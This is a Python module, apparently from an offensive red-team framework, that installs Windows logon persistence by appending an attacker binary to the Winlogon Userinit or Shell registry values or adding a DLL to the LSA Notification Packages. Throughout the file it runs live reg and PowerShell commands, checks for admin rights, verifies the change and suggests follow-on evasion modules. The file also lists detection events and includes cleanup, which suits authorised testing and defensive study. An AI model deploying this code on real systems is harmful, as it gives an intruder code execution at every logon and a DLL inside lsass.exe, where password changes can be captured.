"""
winxploit.modules.persistence.winlogon_persist - Winlogon Helper Persistence
==============================================================================

Establishes persistence by modifying Winlogon registry values to inject a
DLL or binary into the Windows logon process chain.

**Mechanism**: The ``Winlogon`` process (``winlogon.exe``) is responsible for
handling the Secure Attention Sequence (SAS), managing user sessions, and
launching the shell.  Several registry values control which programs
Winlogon executes:

    - ``Userinit``: normally ``C:\\Windows\\system32\\userinit.exe,``
      Programs listed here run at logon before the shell.  By appending
      an attacker binary, code executes at every interactive logon.

    - ``Shell``: normally ``explorer.exe``.  Replacing or appending to
      this value changes the user shell.

    - ``Notification Packages`` (under ``Lsa``): DLLs listed here are
      loaded by ``lsass.exe`` at boot and receive password-change and
      logon/logoff notifications.

OPSEC considerations:
    - **MEDIUM**: Winlogon keys are monitored by some EDR products and are
      checked by forensic tools like Autoruns.  Modifying ``Userinit`` or
      ``Shell`` is a well-known persistence vector.  Notification packages
      are less commonly inspected but more dangerous (LSASS context).
    - Registry modifications generate Sysmon Event ID 13.

Detection surface:
    - Sysmon Event ID 13 (registry value set for Winlogon keys)
    - Sysmon Event ID 1 (process creation of injected binary at logon)
    - Sysmon Event ID 7 (image load for notification package DLL)
    - Autoruns / SysInternals inspection
    - Well-known persistence vector (MEDIUM OPSEC)

Prerequisites:
    - Local Administrator access (all methods require HKLM writes).

MITRE ATT&CK: T1547.004 (Boot or Logon Autostart Execution: Winlogon
               Helper DLL)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_WINLOGON_KEY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
_LSA_KEY = r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa"


class WinlogonPersistence(BaseModule):
    """Establish persistence via Winlogon helper DLL / binary injection.

    Modifies Winlogon registry values to execute an attacker payload at
    every user logon.  Three methods are supported:

    - **userinit**: Appends a binary path to the ``Userinit`` value.
      The original ``userinit.exe`` is preserved (comma-separated).
    - **shell**: Appends to (not replaces) the ``Shell`` value to avoid
      breaking the user desktop.  Explorer.exe remains the primary shell.
    - **notification_package**: Adds a DLL to the LSA Notification Packages.
      The DLL is loaded by ``lsass.exe`` and receives password notifications.

    Workflow:
        1. Verify Administrator privileges.
        2. Sanitize DLL/binary path inputs.
        3. Back up the current registry value.
        4. Modify the value to include the payload (appending, not replacing).
        5. Verify the modification.
        6. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/winlogon"
    description = (
        "Modify Winlogon registry values (Userinit, Shell, or Notification "
        "Packages) to execute a payload at every user logon"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/004/",
        "https://docs.microsoft.com/en-us/windows/win32/secauthn/registering-the-notification-dll",
        "https://www.sans.org/blog/investigating-winlogon-persistence/",
    ]
    mitre_attack = ["T1547.004"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry value modification (Sysmon Event ID 13)",
        "Modified Userinit/Shell/Notification Package visible in Autoruns",
        "Process creation at logon (Sysmon Event ID 1)",
        "DLL image load by lsass.exe for notification packages (Sysmon Event ID 7)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _modification_made: bool
    _method: str
    _original_value: str
    _reg_key: str
    _reg_value_name: str

    def __init__(self) -> None:
        self._modification_made = False
        self._method = ""
        self._original_value = ""
        self._reg_key = ""
        self._reg_value_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="METHOD",
            description="Winlogon persistence method",
            option_type=OptionType.ENUM,
            required=True,
            default="userinit",
            choices=["userinit", "shell", "notification_package"],
        )
        self.register_option(
            name="DLL_PATH",
            description="Path to DLL (for notification_package method)",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="BINARY_PATH",
            description="Path to binary (for userinit/shell methods)",
            option_type=OptionType.PATH,
            required=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for Winlogon persistence.

        Validates:
            1. Target is Windows.
            2. Administrator privileges.
            3. Correct option (DLL_PATH or BINARY_PATH) for the chosen method.
            4. Target registry key is accessible.
        """
        method = str(self.get_option("METHOD")).lower()
        dll_path = self.get_option("DLL_PATH")
        binary_path = self.get_option("BINARY_PATH")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Winlogon persistence requires Administrator privileges"
                )

            # Validate method + option combination
            if method == "notification_package" and not dll_path:
                return CheckResult.not_vulnerable(
                    details="notification_package method requires DLL_PATH"
                )
            if method in ("userinit", "shell") and not binary_path:
                return CheckResult.not_vulnerable(
                    details=f"{method} method requires BINARY_PATH"
                )

            # Sanitize path input in check phase
            try:
                path_to_check = dll_path if method == "notification_package" else binary_path
                if path_to_check:
                    sanitize_command_arg(path_to_check)
            except ValueError as exc:
                return CheckResult.not_vulnerable(
                    details=f"Invalid path input: {exc}"
                )

            # Check registry key accessibility
            reg_key = _LSA_KEY if method == "notification_package" else _WINLOGON_KEY
            stdout, _, rc = await self._exec(
                session, f'reg query "{reg_key}" 2>nul'
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details=f"Cannot access registry key: {reg_key}"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Winlogon {method} persistence available -- "
                    f"Administrator access confirmed"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Install Winlogon persistence.

        Steps:
            1. Sanitize DLL/binary path inputs.
            2. Back up the current registry value.
            3. Modify the value to include the payload.
            4. Verify the modification.
            5. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Winlogon Helper")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        method = str(self.get_option("METHOD")).lower()
        dll_path = self.get_option("DLL_PATH") or ""
        binary_path = self.get_option("BINARY_PATH") or ""

        # Sanitize DLL/binary path inputs
        try:
            if dll_path:
                dll_path = sanitize_command_arg(dll_path)
            if binary_path:
                binary_path = sanitize_command_arg(binary_path)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        self._method = method

        output_lines.append(f"[*] Method  : {method}")
        if method == "notification_package":
            output_lines.append(f"[*] DLL     : {dll_path}")
        else:
            output_lines.append(f"[*] Binary  : {binary_path}")
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="Winlogon persistence requires Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            if method == "userinit":
                result = await self._install_userinit(
                    session, binary_path, output_lines, artifacts
                )
            elif method == "shell":
                result = await self._install_shell(
                    session, binary_path, output_lines, artifacts
                )
            elif method == "notification_package":
                result = await self._install_notification_package(
                    session, dll_path, output_lines, artifacts
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown method: {method}",
                    output="\n".join(output_lines),
                )

            if result is not None:
                return result

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Winlogon persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("[*] Detection surface:")
        output_lines.append("    - Sysmon Event ID 13 (registry value set)")
        output_lines.append("    - Sysmon Event ID 1 (process creation at logon)")
        if method == "notification_package":
            output_lines.append(
                "    - Sysmon Event ID 7 (DLL loaded by lsass.exe)"
            )
        output_lines.append("    - Well-known persistence (MEDIUM OPSEC)")
        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": f"winlogon_{method}",
                "method": method,
                "dll_path": dll_path if method == "notification_package" else None,
                "binary_path": binary_path if method != "notification_package" else None,
                "original_value": self._original_value,
                "registry_key": self._reg_key,
                "registry_value": self._reg_value_name,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.004"],
            next_recommended=[
                "persistence/lsa_security_package",
                "persistence/print_monitor",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original Winlogon registry value.

        Returns ``True`` if the original value was successfully restored.
        """
        if not self._modification_made:
            return True

        try:
            if self._method == "notification_package":
                # Restore original notification packages
                if self._original_value:
                    _, _, rc = await self._exec(
                        session,
                        f'reg add "{self._reg_key}" '
                        f'/v "{self._reg_value_name}" '
                        f'/t REG_MULTI_SZ /d "{self._original_value}" /f',
                    )
                    if rc == 0:
                        self._modification_made = False
                        return True
            else:
                # Restore original Userinit or Shell value
                if self._original_value:
                    _, _, rc = await self._exec(
                        session,
                        f'reg add "{self._reg_key}" '
                        f'/v "{self._reg_value_name}" '
                        f'/t REG_SZ /d "{self._original_value}" /f',
                    )
                    if rc == 0:
                        self._modification_made = False
                        return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Method-specific installation
    # ======================================================================

    async def _install_userinit(
        self,
        session: Any,
        binary_path: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> ModuleResult | None:
        """Append a binary to the Userinit registry value.

        Preserves the original ``userinit.exe`` entry by appending the
        payload path after a comma.  The Userinit value is comma-separated.
        """
        self._reg_key = _WINLOGON_KEY
        self._reg_value_name = "Userinit"

        output_lines.append("[*] Reading current Userinit value ...")
        current = await self._read_reg_value(
            session, _WINLOGON_KEY, "Userinit"
        )
        if not current:
            current = r"C:\Windows\system32\userinit.exe,"

        self._original_value = current
        output_lines.append(f"[*] Current value: {current}")

        # Check if payload is already appended
        if binary_path.lower() in current.lower():
            output_lines.append(
                "[!] Binary already in Userinit value -- no modification needed"
            )
            return None

        # Append payload (Userinit values are comma-separated)
        # Ensure the original value ends with a comma before appending
        new_value = f"{current.rstrip(',')},{binary_path},"
        output_lines.append(f"[*] New value: {new_value}")
        output_lines.append("")

        output_lines.append("[*] Writing modified Userinit value ...")
        _, stderr, rc = await self._exec(
            session,
            f'reg add "{_WINLOGON_KEY}" /v "Userinit" '
            f'/t REG_SZ /d "{new_value}" /f',
        )
        if rc != 0:
            error_detail = stderr.strip()
            return ModuleResult.failure(
                error=f"Failed to modify Userinit: {error_detail}",
                output="\n".join(output_lines),
            )

        self._modification_made = True
        output_lines.append("[+] Userinit value modified (appended, not replaced)")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_WINLOGON_KEY}\\Userinit",
                action=ArtifactAction.MODIFIED,
                cleanup_command=(
                    f'reg add "{_WINLOGON_KEY}" /v "Userinit" '
                    f'/t REG_SZ /d "{self._original_value}" /f'
                ),
                description=(
                    f"Winlogon Userinit modified to include {binary_path}"
                ),
            )
        )

        # Verify
        output_lines.append("[*] Verifying modification ...")
        readback = await self._read_reg_value(session, _WINLOGON_KEY, "Userinit")
        if readback and binary_path.lower() in readback.lower():
            output_lines.append("[+] Modification verified")
        else:
            output_lines.append("[!] Could not verify modification")
        output_lines.append("")

        output_lines.append("[*] Persistence summary:")
        output_lines.append("    Method   : Userinit append")
        output_lines.append(f"    Binary   : {binary_path}")
        output_lines.append("    Trigger  : every interactive logon")
        output_lines.append("    Context  : user session (before shell)")

        return None

    async def _install_shell(
        self,
        session: Any,
        binary_path: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> ModuleResult | None:
        """Append to the Shell registry value (not replace).

        Preserves ``explorer.exe`` as the primary shell to avoid breaking
        the user desktop.  The payload is appended after a comma.
        """
        self._reg_key = _WINLOGON_KEY
        self._reg_value_name = "Shell"

        output_lines.append("[*] Reading current Shell value ...")
        current = await self._read_reg_value(
            session, _WINLOGON_KEY, "Shell"
        )
        if not current:
            current = "explorer.exe"

        self._original_value = current
        output_lines.append(f"[*] Current value: {current}")

        # Check if payload is already appended
        if binary_path.lower() in current.lower():
            output_lines.append(
                "[!] Binary already in Shell value -- no modification needed"
            )
            return None

        # Append payload (comma-separated) -- preserve explorer.exe
        new_value = f"{current},{binary_path}"
        output_lines.append(f"[*] New value: {new_value}")
        output_lines.append(
            "[*] Note: explorer.exe preserved as primary shell"
        )
        output_lines.append("")

        output_lines.append("[*] Writing modified Shell value ...")
        _, stderr, rc = await self._exec(
            session,
            f'reg add "{_WINLOGON_KEY}" /v "Shell" '
            f'/t REG_SZ /d "{new_value}" /f',
        )
        if rc != 0:
            error_detail = stderr.strip()
            return ModuleResult.failure(
                error=f"Failed to modify Shell: {error_detail}",
                output="\n".join(output_lines),
            )

        self._modification_made = True
        output_lines.append("[+] Shell value modified (appended, not replaced)")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_WINLOGON_KEY}\\Shell",
                action=ArtifactAction.MODIFIED,
                cleanup_command=(
                    f'reg add "{_WINLOGON_KEY}" /v "Shell" '
                    f'/t REG_SZ /d "{self._original_value}" /f'
                ),
                description=(
                    f"Winlogon Shell modified to include {binary_path}"
                ),
            )
        )

        output_lines.append("[*] Verifying modification ...")
        readback = await self._read_reg_value(session, _WINLOGON_KEY, "Shell")
        if readback and binary_path.lower() in readback.lower():
            output_lines.append("[+] Modification verified")
        else:
            output_lines.append("[!] Could not verify modification")
        output_lines.append("")

        output_lines.append("[*] Persistence summary:")
        output_lines.append("    Method   : Shell append")
        output_lines.append(f"    Binary   : {binary_path}")
        output_lines.append("    Trigger  : every interactive logon")
        output_lines.append("    Context  : user session (replaces/augments shell)")

        return None

    async def _install_notification_package(
        self,
        session: Any,
        dll_path: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> ModuleResult | None:
        """Add a DLL to the LSA Notification Packages list."""
        self._reg_key = _LSA_KEY
        self._reg_value_name = "Notification Packages"

        output_lines.append("[*] Reading current Notification Packages ...")
        current = await self._read_reg_value(
            session, _LSA_KEY, "Notification Packages"
        )
        if not current:
            current = "scecli"

        self._original_value = current
        output_lines.append(f"[*] Current packages: {current}")

        # DLL name without extension for Notification Packages
        dll_name = dll_path.rsplit("\\", 1)[-1]
        if dll_name.lower().endswith(".dll"):
            dll_name = dll_name[:-4]

        if dll_name.lower() in current.lower():
            output_lines.append(
                f"[!] '{dll_name}' already in Notification Packages"
            )
            return None

        # REG_MULTI_SZ entries are separated by \0
        output_lines.append(f"[*] Adding: {dll_name}")
        output_lines.append("")

        output_lines.append("[*] Writing modified Notification Packages ...")
        # Use PowerShell for REG_MULTI_SZ
        ps_cmd = (
            f"$current = (Get-ItemProperty "
            f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
            f"-Name 'Notification Packages').'Notification Packages'; "
            f"$new = $current + '{dll_name}'; "
            f"Set-ItemProperty "
            f"-Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
            f"-Name 'Notification Packages' -Value $new; "
            f"Write-Output 'PACKAGE_ADDED'"
        )
        stdout, stderr, rc = await self._run_ps(session, ps_cmd)
        if "PACKAGE_ADDED" not in stdout:
            error_detail = stderr.strip() or stdout.strip()
            return ModuleResult.failure(
                error=f"Failed to modify Notification Packages: {error_detail}",
                output="\n".join(output_lines),
            )

        self._modification_made = True
        output_lines.append(f"[+] Notification package '{dll_name}' added")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_LSA_KEY}\\Notification Packages",
                action=ArtifactAction.MODIFIED,
                description=(
                    f"LSA Notification Package '{dll_name}' added "
                    f"(DLL: {dll_path})"
                ),
            )
        )
        output_lines.append("")

        output_lines.append("[*] Persistence summary:")
        output_lines.append("    Method   : Notification Package")
        output_lines.append(f"    DLL      : {dll_path}")
        output_lines.append(f"    Package  : {dll_name}")
        output_lines.append("    Trigger  : boot (loaded by lsass.exe)")
        output_lines.append("    Context  : NT AUTHORITY\\SYSTEM (lsass.exe)")
        output_lines.append("    Note: Receives password-change notifications")

        return None

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()

    async def _read_reg_value(
        self, session: Any, reg_key: str, value_name: str
    ) -> str:
        """Read a registry value and return its data."""
        stdout, _, rc = await self._exec(
            session,
            f'reg query "{reg_key}" /v "{value_name}" 2>nul',
        )
        if rc != 0 or not stdout:
            return ""
        match = re.search(
            rf"{re.escape(value_name)}\s+REG_\w+\s+(.+)",
            stdout,
            re.IGNORECASE,
        )
        return match.group(1).strip() if match else ""
